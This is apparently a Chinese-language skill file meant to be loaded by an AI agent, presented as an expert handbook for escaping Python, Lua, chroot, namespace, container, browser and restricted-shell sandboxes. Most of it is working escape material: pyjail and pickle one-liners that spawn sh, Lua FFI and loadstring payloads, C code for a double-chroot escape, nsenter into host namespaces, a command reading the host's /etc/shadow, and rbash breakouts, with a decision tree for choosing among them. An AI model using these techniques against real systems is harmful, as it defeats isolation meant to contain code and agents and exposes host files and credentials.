---
name: sandbox-escape-techniques
description: >-
  沙箱逃逸手册。在需要从 Python 沙箱、Lua 沙箱、seccomp 过滤器、chroot 监狱、容器/Docker、浏览器沙箱或 namespace 隔离中逃逸，以实现不受限制的代码执行或文件访问时使用。
---

# SKILL：沙箱逃逸——专家攻击手册

> **AI 加载指令**：跨 Python、Lua、seccomp、chroot、Docker/容器以及浏览器沙箱场景的专家级沙箱逃逸技术。涵盖 CTF pyjail 模式、seccomp 架构混淆、chroot fd 泄漏、namespace 逃逸以及 Mojo IPC 滥用。提炼自 ctf-wiki 的沙箱章节和真实世界的容器逃逸案例。基础模型常常忽略不同沙箱类型之间的区别，从而套用错误的逃逸技术。

## 0. 相关路由

- [browser-exploitation-v8](../browser-exploitation-v8/SKILL.md) — 在浏览器沙箱逃逸之前用于 renderer RCE 的 V8 利用
- [container-escape-techniques](../container-escape-techniques/SKILL.md) — Docker/容器专用的逃逸技术
- [kernel-exploitation](../kernel-exploitation/SKILL.md) — 用于容器/namespace 逃逸的内核利用
- [linux-privilege-escalation](../linux-privilege-escalation/SKILL.md) — 逃逸后的提权

### 进阶参考

- [PYTHON_SANDBOX_ESCAPE.md](./PYTHON_SANDBOX_ESCAPE.md) — 完整 pyjail 方法论：`__builtins__` 恢复、关键字绕过、AST 绕过、pickle 逃逸
- [SECCOMP_BYPASS.md](./SECCOMP_BYPASS.md) — 架构混淆、io_uring 绕过、ptrace 绕过、允许的 syscall 链

---

## 1. 沙箱类型识别

| 沙箱类型 | 指标 | 典型场景 |
|---|---|---|
| Python 沙箱（pyjail） | 受限的 builtins、被过滤的关键字、`exec`/`eval` 可用 | CTF、在线评测、Jupyter |
| Lua 沙箱 | 无 `os`、`io` 模块；受限的 metatable | 游戏脚本、配置 |
| seccomp | syscall 过滤、`prctl(PR_SET_SECCOMP)` | CTF pwn、容器加固 |
| chroot | 切换根文件系统、受限的 `/proc` 访问 | 传统隔离 |
| Docker/容器 | Namespace、cgroups、缩减的能力 | 云、微服务 |
| 浏览器（renderer） | OS 级沙箱（Linux 上为 seccomp-bpf + namespaces） | Chrome、Firefox |
| Namespace 隔离 | PID/mount/network/user namespace | 容器运行时 |

---

## 2. PYTHON 沙箱逃逸（概述）

完整方法论见 [PYTHON_SANDBOX_ESCAPE.md](./PYTHON_SANDBOX_ESCAPE.md)。

### 快速参考

| 技术 | 单行命令 |
|---|---|
| 子类遍历 | `().__class__.__bases__[0].__subclasses__()` → 查找 `os._wrap_close` → `__init__.__globals__['system']` |
| 导入恢复 | `__builtins__.__import__('os').system('sh')` |
| getattr 绕过 | `getattr(getattr(__builtins__, '__imp'+'ort__'), '__call__')('os')` |
| chr 构造 | `eval(chr(95)+chr(95)+'import'+chr(95)+chr(95))` |
| Pickle 逃逸 | `pickle.loads(b"cos\nsystem\n(S'sh'\ntR.")` |
| Code object | 构造 `types.CodeType(...)` 然后使用自定义字节码 `exec()` |

---

## 3. LUA 沙箱逃逸

### 受限环境绕过

```lua
-- If debug library available:
debug.getinfo(1)                    -- information leakage
debug.getregistry()                 -- access global registry
debug.getupvalue(func, 1)           -- read closed-over variables
debug.setupvalue(func, 1, new_val)  -- overwrite upvalues

-- Recover os module via debug:
local getupvalue = debug.getupvalue
-- Walk upvalues of known functions to find references to os/io

-- If loadstring available:
loadstring("os.execute('sh')")()

-- If string.dump available:
-- Dump function bytecode, patch it, load modified function

-- Metatables escape:
-- If rawset/rawget blocked but __index/__newindex exists:
-- Forge metatable chain to access restricted globals
```

### Lua FFI 逃逸（LuaJIT）

```lua
-- LuaJIT FFI provides C function access
local ffi = require("ffi")
ffi.cdef[[ int system(const char *command); ]]
ffi.C.system("sh")

-- If require is blocked but ffi is preloaded:
-- Find ffi via package.loaded or debug.getregistry
```

---

## 4. CHROOT 逃逸

| 技术 | 条件 | 方法 |
|---|---|---|
| 打开指向真实根目录的 fd | 从 chroot 外部泄漏的文件描述符 | `fchdir(leaked_fd)` 然后 `chroot(".")` |
| 双重 chroot | 进程在 chroot 内为 root | `mkdir("x"); chroot("x"); chdir("../../../..")` |
| TIOCSTI ioctl | 终端访问（fd 0 是 TTY） | 通过 `ioctl(0, TIOCSTI, &c)` 向父 shell 注入按键 |
| /proc 访问 | chroot 内挂载了 `/proc` | `/proc/1/root/` → 访问真实根文件系统 |
| ptrace | CAP_SYS_PTRACE | 附加到 chroot 外的进程 |
| Mount namespace | 特权 | 将真实根目录挂载到 chroot 中 |

### 双重 Chroot 逃逸

```c
// Must be root inside chroot
mkdir("/tmp/escape", 0755);
chroot("/tmp/escape");          // new chroot inside old chroot
// Old CWD is now outside the new chroot
// Navigate up to real root:
for (int i = 0; i < 100; i++) chdir("..");
chroot(".");                     // now at real root
execl("/bin/sh", "sh", NULL);
```

---

## 5. 浏览器沙箱逃逸（概述）

### Chrome 沙箱架构（Linux）

```
Renderer Process:
  ├── seccomp-bpf (syscall filter)
  ├── PID namespace (isolated PIDs)
  ├── Network namespace (no direct network)
  ├── Mount namespace (minimal filesystem)
  └── Reduced capabilities (no CAP_SYS_ADMIN etc.)
```

### 逃逸向量

| 向量 | 描述 |
|---|---|
| Mojo IPC 漏洞 | 浏览器进程中 Mojo 接口处理器的 UAF 或类型混淆 |
| 共享内存破坏 | 破坏 renderer 与 browser 之间的共享内存段 |
| GPU 进程漏洞 | 利用沙箱较弱的 GPU 进程作为跳板 |
| 内核利用 | 通过内核漏洞直接逃逸（绕过所有沙箱） |
| 信号处理 | 跨沙箱边界的信号投递竞态条件 |

### Mojo 接口攻击模式

```
1. Renderer RCE achieved (via V8/Blink bug)
2. Enumerate available Mojo interfaces from renderer
3. Find vulnerable interface (UAF on message handling, integer overflow in parameter validation)
4. Craft malicious Mojo message → trigger bug in browser process
5. Browser process is unsandboxed → full system access
```

---

## 6. NAMESPACE 逃逸

### User Namespace 提权

```bash
# If allowed to create user namespaces (unprivileged):
unshare -Urm  # Create new user + mount namespace as root inside
# Inside namespace: can mount, modify, etc.
# Escape requires kernel bug or misconfiguration
```

### PID Namespace 逃逸

```bash
# If /proc is from host (misconfigured container):
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
# Enters init process namespaces → host access
```

### Mount Namespace 技巧

```bash
# If can see host filesystem via /proc/1/root:
ls -la /proc/1/root/  # host root filesystem
cat /proc/1/root/etc/shadow  # read host files

# If can mount:
mount -t proc proc /proc
# Access host /proc entries
```

---

## 7. RBASH / 受限 SHELL 逃逸

| 技术 | 方法 |
|---|---|
| vi/vim | `:!/bin/bash` 或 `:set shell=/bin/bash` 然后 `:shell` |
| less/more | `!/bin/bash` |
| awk | `awk 'BEGIN {system("/bin/bash")}'` |
| find | `find / -exec /bin/bash \;` |
| python/perl/ruby | `python -c 'import pty;pty.spawn("/bin/bash")'` |
| ssh | `ssh user@host -t /bin/bash` |
| 环境变量 | `export PATH=/usr/bin:/bin; /bin/bash` |
| cp | 将 `/bin/bash` 复制到允许的目录 |
| git | `git help config` → 然后在分页器中 `!/bin/bash` |
| 编码 | `echo /bin/bash | base64 -d | sh` |

---

## 8. 决策树

```
What type of sandbox?
├── Python sandbox (pyjail)?
│   └── See PYTHON_SANDBOX_ESCAPE.md
│       ├── __builtins__ available? → direct import
│       ├── Subclass walk: ().__class__.__bases__[0].__subclasses__()
│       ├── Keywords filtered? → chr()/getattr() construction
│       └── eval/exec available? → code object manipulation
│
├── Lua sandbox?
│   ├── debug library available? → getregistry/getupvalue
│   ├── FFI available (LuaJIT)? → ffi.C.system()
│   ├── loadstring available? → load arbitrary code
│   └── All restricted? → metatable chain exploitation
│
├── seccomp filter?
│   └── See SECCOMP_BYPASS.md
│       ├── Architecture confusion (32-bit syscalls from 64-bit)
│       ├── Allowed syscalls → ORW chain
│       ├── io_uring allowed? → bypass via io_uring
│       └── ptrace allowed? → debug child process
│
├── chroot jail?
│   ├── Root inside chroot? → double chroot escape
│   ├── Leaked fd? → fchdir to real root
│   ├── /proc mounted? → /proc/1/root access
│   └── Terminal access? → TIOCSTI injection
│
├── Container / Docker?
│   ├── Privileged container? → mount host, load kernel module
│   ├── Mounted docker.sock? → docker API → escape
│   ├── See ../container-escape-techniques/SKILL.md
│   └── Kernel exploit → full escape
│
├── Browser sandbox?
│   ├── Have renderer RCE? → target Mojo IPC for browser escape
│   ├── GPU process accessible? → less-sandboxed stepping stone
│   └── Kernel exploit → bypass sandbox entirely
│
└── Restricted shell (rbash)?
    └── Find any interactive program (vi, less, python, awk, git)
```
